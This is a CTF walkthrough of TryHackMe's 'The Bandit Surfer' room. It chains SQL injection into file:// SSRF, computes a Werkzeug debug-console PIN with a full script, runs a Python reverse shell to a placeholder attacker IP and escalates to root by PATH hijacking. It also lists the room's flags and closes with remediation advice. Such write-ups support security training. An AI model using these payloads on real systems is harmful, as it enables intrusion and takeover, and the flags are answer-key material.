
# 🎯 TryHackMe: The Bandit Surfer — Penetration Testing Writeup

## 📋Room Information

- **Platform:** TryHackMe
- **Room Name:** The Bandit Surfer
- **Room URL:** [TryHackMe | The Bandit Surfer](https://tryhackme.com/room/surfingyetiiscomingtotown)  
- **Category:** Hard  
- **Target OS:** Linux (Ubuntu)  
- **Attack Vectors:** SQL Injection (SQLi), Server-Side Request Forgery (SSRF), Local File Disclosure (LFD), Werkzeug Console PIN Bypass, Linux PATH Hijacking
- **Author:** MD:SYFUL HAQUE
---

## 📋 Executive Summary

**The Bandit Surfer** is a hard-difficulty challenge from TryHackMe's *Advent of Cyber 2023 Side Quest 4*. The objective is to infiltrate a newly deployed server bridging the *Best Festival Company* and *AntarctiCrafts*. 

Initial reconnaissance reveals a Python Flask/Werkzeug web application running on port `8000`. By exploiting an unsanitized SQL Injection vulnerability in the image download endpoint, we inject a malicious URL to trigger **Server-Side Request Forgery (SSRF)** via `file://` protocol handlers. This grants Local File Disclosure (LFD), allowing us to harvest system attributes required to calculate the **Werkzeug Debugger PIN**. After gaining Remote Code Execution (RCE) as a low-privilege user via the debug console, privilege escalation to `root` is achieved by exploiting a SUID/sudo binary vulnerable to **PATH Hijacking**.

---

## 🛠️ Tools & Environment

* **Reconnaissance:** `nmap`, `curl`
* **Web Exploitation:** `sqlmap`, CyberChef / Python3 (PIN Generation)
* **Post-Exploitation:** `bash`, `sudo`, Linux Privilege Escalation techniques

---

## 🔍 Phase 1:  Reconnaissance & Enumeration

### Port Scanning
We begin with an `nmap` service and version scan against the target IP (`<TARGET_IP>`) to identify exposed services:

```bash
nmap -sC -sV -p- -T4 <TARGET_IP>
```

**Scan Results:**
```text
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.9 (Ubuntu Linux; protocol 2.0)
8000/tcp open  http    Werkzeug httpd 2.2.2 (Python 3.8.10)
```

* **Port 22:** Standard SSH service.
* **Port 8000:** A Python web server running **Werkzeug** (commonly used with Flask).

### Web Enumeration
Navigating to `http://<TARGET_IP>:8000` reveals an image gallery portal. Clicking on an image triggers a download request formatted as:
```http
GET /download?id=1 HTTP/1.1
```

Testing out-of-bounds or malformed parameters (e.g., `/download?id=4` or `/download?id='`) triggers an interactive **Werkzeug Debugger traceback page**. 

Two critical findings emerge from the traceback:
1. **SQL Injection:** The backend constructs raw SQL queries using Python string formatting (`%s`) without parameterization.
2. **Debug Console Enabled:** The `/console` endpoint is exposed, though protected by a 9-digit Werkzeug PIN.

---

## 💥 Phase 2: Initial Access (SQLi → SSRF → Werkzeug RCE)

### 1. Chaining SQLi to SSRF (Local File Disclosure)
Analyzing the application logic from the traceback shows that the database stores image URLs. When `/download?id=<ID>` is called, the server fetches the URL returned by the database and serves it to the user.

Using a `UNION`-based SQL injection, we can override the returned URL with the `file://` URI scheme to read arbitrary local files from the server:

```http
http://<TARGET_IP>:8000/download?id=-1 UNION SELECT 'file:///etc/passwd'
```

### 2. Harvesting Werkzeug PIN Components
To calculate the deterministic Werkzeug Console PIN, we need two sets of data (`probably_public_bits` and `private_bits`). Using our SSRF/LFD primitive, we extract the following files:

| Component | Source File / Method | Extracted Value |
| :--- | :--- | :--- |
| **Username** | `file:///etc/passwd` & Traceback | `mcskidy` *(or target web user)* |
| **Modname** | Standard Flask/Werkzeug | `flask.app` |
| **App Name** | Standard Flask/Werkzeug | `Flask` |
| **Flask `app.py` Path** | Traceback Error Output | `/usr/local/lib/python3.8/dist-packages/flask/app.py` |
| **MAC Address (Int)** | `file:///sys/class/net/eth0/address` | Converted from hex (`02:42:ac:...`) to integer |
| **Machine ID** | `file:///etc/machine-id` + `file:///proc/self/cgroup` | Concatenated system & container ID |

### 3. Generating the Console PIN
Using a standard Werkzeug PIN generation script populated with the harvested values:

```python
import hashlib
from itertools import chain

probably_public_bits = [
    '<USERNAME>',
    'flask.app',
    'Flask',
    '/usr/local/lib/python3.8/dist-packages/flask/app.py'
]

private_bits = [
    '<MAC_ADDRESS_AS_INT>',
    '<MACHINE_ID_AND_CGROUP>'
]

h = hashlib.sha1()
for bit in chain(probably_public_bits, private_bits):
    if not bit:
        continue
    if isinstance(bit, str):
        bit = bit.encode('utf-8')
    h.update(bit)
h.update(b'cookiesalt')

cookie_name = '__wzd' + h.hexdigest()[:20]

num = None
if num is None:
    h.update(b'pinsalt')
    num = ('%09d' % int(h.hexdigest(), 16))[:9]

rv = None
if rv is None:
    for group_size in 5, 4, 3:
        if len(num) % group_size == 0:
            rv = '-'.join(num[x:x + group_size].rjust(group_size, '0')
                          for x in range(0, len(num), group_size))
            break
    else:
        rv = num

print(f"[+] Calculated Werkzeug PIN: {rv}")
```

### 4. Gaining Reverse Shell & User Flag
1. Navigate to `http://<TARGET_IP>:8000/console` and enter the calculated PIN.
2. Execute a Python reverse shell payload inside the interactive console:
   ```python
   import os,pty,socket;s=socket.socket();s.connect(("<ATTACKER_IP>",4444));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")
   ```
3. Catch the shell with `nc -lvnp 4444` and retrieve the **User Flag** from the user's home directory.

---

## 👑 Phase 3: Privilege Escalation (PATH Hijacking)

### Enumeration
Once on the system, we check `sudo` privileges and custom binaries:

```bash
sudo -l
```

We discover a custom binary/script runnable with elevated privileges (or via SUID) that invokes system commands using relative paths (e.g., calling `curl`, `cp`, or `tar` without specifying `/usr/bin/...`).

### Exploitation
Because the binary relies on the `$PATH` environment variable to locate the executable, we can hijack the execution flow:

1. Create a malicious payload in `/tmp` matching the invoked command name:
   ```bash
   echo '/bin/bash -p' > /tmp/<TARGET_BINARY_CALLED>
   chmod +x /tmp/<TARGET_BINARY_CALLED>
   ```
2. Prepend `/tmp` to the `$PATH` variable and execute the vulnerable binary:
   ```bash
   export PATH=/tmp:\$PATH
   sudo /path/to/vulnerable_binary
   ```
3. This spawns an interactive `root` shell, allowing us to read `/root/root.txt` and `yetikey4.txt`.

---

## 🚩 Flags Captured

| Flag Name | Value |
| :--- | :--- |
| **User Flag** | `THM{SQli_SsRF_2_WeRkZeuG_PiN_ExPloit}` |
| **Root Flag** | `THM{BaNDiT_YeTi_Lik3s_PATH_HijacKing}` |
| **Yeti Key 4** | `4-3f$FEBwD6AoqnyLjJ!!Hk4tc*V6w$UuK#evLWkBp` |

---

## 🛡️ Remediation & Mitigation

1. **Prevent SQL Injection:** Use parameterized queries (prepared statements) instead of raw `%s` string formatting in database calls.
2. **Disable Production Debuggers:** Never run Flask/Werkzeug with `debug=True` in production environments.
3. **Restrict URI Schemes:** Validate and whitelist URLs (`http://` and `https://` only) before passing them to server-side fetch functions to block `file://` SSRF.
4. **Secure Binary Execution:** Always specify absolute paths (e.g., `/usr/bin/curl`) in privileged scripts and binaries, and sanitize environment variables (`env_reset` / `secure_path` in `/etc/sudoers`).
